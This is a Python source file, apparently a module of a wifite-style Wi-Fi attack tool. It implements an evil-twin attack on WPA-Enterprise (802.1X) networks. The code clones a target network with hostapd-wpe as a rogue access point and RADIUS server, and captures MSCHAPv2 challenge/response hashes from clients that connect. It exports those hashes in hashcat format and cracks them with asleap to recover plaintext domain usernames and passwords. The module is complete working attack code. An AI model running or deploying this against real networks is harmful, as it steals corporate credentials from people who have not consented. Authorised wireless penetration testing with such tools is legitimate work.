#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
wpa_enterprise.py — WPA-Enterprise (802.1X) Attack Module

Attack chain:
  1. Spin up rogue AP (hostapd-wpe or hostapd with custom config)
  2. Deploy embedded RADIUS server (hostapd-wpe handles this) 
  3. Force EAP downgrade → MSCHAPv2 (weakest EAP type attackable offline)
  4. Capture MSCHAPv2 challenge/response hashes from connecting clients
  5. Dump hashes in hashcat format (-m 5500 NTLM, -m 5600 NTLMv2)
  6. Optionally crack with asleap/hashcat for plaintext DOMAIN\\user:password

Tools needed:
  - hostapd-wpe  (rogue RADIUS AP)  — apt install hostapd-wpe
  - asleap       (MSCHAPv2 cracker) — apt install asleap
  - freeradius   (optional full RADIUS) — apt install freeradius

Usage:
    attack = AttackWPAEnterprise(target)
    attack.run()
"""

import os
import re
import time
import subprocess
import threading
from ..config import Configuration
from ..util.color import Color
from ..util.process import Process
from ..util.logger import log_info, log_debug, log_warning, log_error


# Default rogue RADIUS / hostapd-wpe config template
HOSTAPD_WPE_CONF = """
interface={interface}
ssid={essid}
channel={channel}
wpa=2
wpa_key_mgmt=WPA-EAP
wpa_pairwise=CCMP TKIP
rsn_pairwise=CCMP
ieee8021x=1
eapol_key_index_workaround=0

# RADIUS server (built-in hostapd-wpe)
eap_server=1
eap_user_file=/etc/hostapd-wpe/hostapd-wpe.eap_user
ca_cert=/etc/hostapd-wpe/certs/ca.pem
server_cert=/etc/hostapd-wpe/certs/server.pem
private_key=/etc/hostapd-wpe/certs/server.key
private_key_passwd=whatever
dh_file=/etc/hostapd-wpe/certs/dh

# WPE-specific options (writes captured creds to wpe.log)
wpe_logfile=/tmp/wifite_wpe_{bssid_clean}.log
"""

# EAP types to downgrade from (order = what we accept, client picks lowest)
EAP_DOWNGRADE_ORDER = [
    'PEAP',    # Client sends MSCHAPv2 inside TLS tunnel → crackable
    'TTLS',    # Also carries MSCHAPv2
    'LEAP',    # Older, directly crackable with asleap
]


class MSCHAPv2Hash:
    """Represents a captured MSCHAPv2 challenge/response pair."""

    def __init__(self, username, challenge, response, domain='', essid=''):
        self.username = username
        self.challenge = challenge
        self.response = response
        self.domain = domain
        self.essid = essid
        self.cracked_password = None

    def to_hashcat_format(self):
        """Format for hashcat -m 5600 (NetNTLMv2)."""
        return f'{self.username}::{self.domain}:{self.challenge}:{self.response[:32]}:{self.response[32:]}'

    def to_asleap_format(self):
        """Format for asleap cracking."""
        return f'username={self.username}\tchallenge={self.challenge}\tresponse={self.response}'

    def __str__(self):
        cracked = f' → {self.cracked_password}' if self.cracked_password else ''
        return f'{self.domain}\\{self.username}{cracked}'


class AttackWPAEnterprise:
    """
    WPA-Enterprise (802.1X) attack module.

    Deploys a rogue RADIUS server via hostapd-wpe, captures EAP handshakes,
    and extracts MSCHAPv2 hashes for offline cracking.
    """

    dependency_name = 'hostapd-wpe'
    dependency_url = 'https://github.com/OpenSecurityResearch/hostapd-wpe'

    def __init__(self, target):
        self.target = target
        self.success = False
        self.captured_hashes = []
        self.hostapd_proc = None
        self._log_file = f'/tmp/wifite_wpe_{target.bssid.replace(":", "")}.log'
        self._conf_file = f'/tmp/wifite_wpe_{target.bssid.replace(":", "")}.conf'
        self._monitor_thread = None
        self._running = False

    @staticmethod
    def can_attack():
        return (
            Process.exists('hostapd-wpe') or
            Process.exists('hostapd')
        )

    def run(self):
        """Main attack entry point."""
        log_info('WPAEnterprise', f'Starting 802.1X attack on {self.target.essid}')
        Color.pl(f'\n{{+}} {{C}}WPA-Enterprise Attack: targeting {{G}}{self.target.essid}{{W}}')
        Color.pl('{+} {C}Deploying rogue RADIUS server (hostapd-wpe)...{W}')

        try:
            # 1. Write hostapd-wpe config
            self._write_config()

            # 2. Start rogue AP process
            if not self._start_rogue_ap():
                Color.pl('{!} {R}Failed to start rogue RADIUS AP{W}')
                return False

            Color.pl('{+} {G}Rogue RADIUS AP running — waiting for clients to connect...{W}')
            Color.pl('{+} {O}Corporate clients will auto-probe for known ESSIDs{W}')
            Color.pl('{!} {C}Press Ctrl+C to stop and extract captured hashes{W}')

            # 3. Monitor WPE log for captured hashes
            self._running = True
            self._monitor_thread = threading.Thread(
                target=self._monitor_captures, daemon=True)
            self._monitor_thread.start()

            # 4. Wait for captures or timeout
            timeout = getattr(Configuration, 'wpa_enterprise_timeout', 300)
            start = time.time()
            while self._running and (time.time() - start) < timeout:
                if self.captured_hashes:
                    Color.pl('\n{+} {G}MSCHAPv2 hash captured! Analyzing...{W}')
                    break
                time.sleep(1)

        except KeyboardInterrupt:
            Color.pl('\n{!} {O}Attack interrupted by user{W}')
        finally:
            self._stop()

        # 5. Process and display/crack captured hashes
        return self._process_captures()

    # ──────────────────────────────────────────────────────────────────────────
    # Rogue AP management
    # ──────────────────────────────────────────────────────────────────────────

    def _write_config(self):
        """Write hostapd-wpe configuration file."""
        channel = getattr(self.target, 'channel', 6)
        bssid_clean = self.target.bssid.replace(':', '')

        conf = HOSTAPD_WPE_CONF.format(
            interface=Configuration.interface,
            essid=self.target.essid,
            channel=channel,
            bssid_clean=bssid_clean,
        )
        with open(self._conf_file, 'w') as f:
            f.write(conf)
        log_debug('WPAEnterprise', f'Config written: {self._conf_file}')

    def _start_rogue_ap(self):
        """Start hostapd-wpe rogue AP process."""
        # Try hostapd-wpe first, fall back to hostapd
        binary = 'hostapd-wpe' if Process.exists('hostapd-wpe') else 'hostapd'
        cmd = [binary, self._conf_file]

        try:
            self.hostapd_proc = subprocess.Popen(
                cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
            )
            time.sleep(2)  # Give hostapd time to start
            if self.hostapd_proc.poll() is not None:
                stderr = self.hostapd_proc.stderr.read().decode()
                log_error('WPAEnterprise', f'hostapd-wpe failed: {stderr}')
                return False
            log_info('WPAEnterprise', f'Rogue AP started (PID {self.hostapd_proc.pid})')
            return True
        except (OSError, FileNotFoundError) as e:
            log_error('WPAEnterprise', f'Failed to start {binary}: {e}')
            return False

    def _stop(self):
        """Stop rogue AP and clean up."""
        self._running = False
        if self.hostapd_proc and self.hostapd_proc.poll() is None:
            self.hostapd_proc.terminate()
            try:
                self.hostapd_proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                self.hostapd_proc.kill()
        # Clean temp files
        for f in (self._conf_file,):
            try:
                os.remove(f)
            except OSError:
                pass

    # ──────────────────────────────────────────────────────────────────────────
    # Hash capture monitoring
    # ──────────────────────────────────────────────────────────────────────────

    def _monitor_captures(self):
        """Tail the WPE log file for new MSCHAPv2 captures."""
        # Wait for log file to appear
        for _ in range(20):
            if os.path.exists(self._log_file):
                break
            time.sleep(0.5)

        seen = set()
        while self._running:
            try:
                if os.path.exists(self._log_file):
                    new_hashes = self._parse_wpe_log(self._log_file)
                    for h in new_hashes:
                        key = f'{h.username}:{h.challenge}'
                        if key not in seen:
                            seen.add(key)
                            self.captured_hashes.append(h)
                            Color.pl(f'\n{{+}} {{G}}[WPE] Captured: {{C}}{h.domain}\\\\{h.username}{{W}}')
                            Color.pl(f'  {{O}}Challenge: {{W}}{h.challenge}')
                            Color.pl(f'  {{O}}Response:  {{W}}{h.response[:32]}...')
            except Exception as e:
                log_debug('WPAEnterprise', f'Log monitor error: {e}')
            time.sleep(1)

    def _parse_wpe_log(self, log_path):
        """
        Parse hostapd-wpe log for MSCHAPv2 hashes.

        WPE log format:
            username: DOMAIN\\user
            challenge: aa:bb:cc:...
            response: aa:bb:cc:...
        """
        hashes = []
        try:
            with open(log_path, 'r', errors='ignore') as f:
                content = f.read()

            # Extract PEAP/MSCHAPv2 blocks
            blocks = re.split(r'(?=username:)', content)
            for block in blocks:
                if 'username:' not in block or 'response:' not in block:
                    continue

                user_m = re.search(r'username:\s*(.+)', block)
                chal_m = re.search(r'challenge:\s*([\w:]+)', block)
                resp_m = re.search(r'response:\s*([\w:]+)', block)

                if user_m and chal_m and resp_m:
                    raw_user = user_m.group(1).strip()
                    domain = ''
                    username = raw_user
                    if '\\' in raw_user:
                        parts = raw_user.split('\\', 1)
                        domain, username = parts[0], parts[1]

                    challenge = chal_m.group(1).replace(':', '')
                    response = resp_m.group(1).replace(':', '')

                    h = MSCHAPv2Hash(
                        username=username,
                        challenge=challenge,
                        response=response,
                        domain=domain,
                        essid=self.target.essid
                    )
                    hashes.append(h)
        except (IOError, OSError):
            pass
        return hashes

    def _process_captures(self):
        """Display, save, and optionally crack captured hashes."""
        if not self.captured_hashes:
            Color.pl('{!} {O}No MSCHAPv2 hashes captured{W}')
            return False

        Color.pl(f'\n{{+}} {{G}}Captured {{C}}{len(self.captured_hashes)}{{G}} MSCHAPv2 hash(es)!{{W}}')

        # Save to file
        save_path = os.path.expanduser(f'~/.wifite/wpe_{self.target.bssid.replace(":", "")}.txt')
        os.makedirs(os.path.dirname(save_path), exist_ok=True)

        with open(save_path, 'w') as f:
            for h in self.captured_hashes:
                f.write(h.to_hashcat_format() + '\n')

        Color.pl(f'{{+}} {{G}}Hashes saved: {{C}}{save_path}{{W}}')
        Color.pl(f'{{+}} {{O}}Crack with: {{W}}hashcat -m 5600 {save_path} rockyou.txt')
        Color.pl(f'{{+}} {{O}}Or:         {{W}}asleap -C {self.captured_hashes[0].challenge} -R {self.captured_hashes[0].response} -W wordlist.txt')

        # Try auto-crack with asleap if available
        if Process.exists('asleap') and Configuration.wordlist:
            Color.pl('{+} {C}Auto-cracking with asleap...{W}')
            for h in self.captured_hashes:
                self._crack_with_asleap(h)

        self.success = len([h for h in self.captured_hashes if h.cracked_password]) > 0
        return self.success

    def _crack_with_asleap(self, mschap_hash):
        """Attempt to crack MSCHAPv2 hash with asleap."""
        try:
            cmd = [
                'asleap',
                '-C', mschap_hash.challenge,
                '-R', mschap_hash.response,
                '-W', Configuration.wordlist,
            ]
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
            for line in result.stdout.splitlines():
                if 'cracked:' in line.lower() or 'password:' in line.lower():
                    password = line.split(':', 1)[-1].strip()
                    mschap_hash.cracked_password = password
                    Color.pl(f'{{+}} {{G}}CRACKED: {{C}}{mschap_hash.domain}\\\\{mschap_hash.username}{{W}} → {{G}}{password}{{W}}')
                    return True
        except Exception as e:
            log_debug('WPAEnterprise', f'asleap error: {e}')
        return False
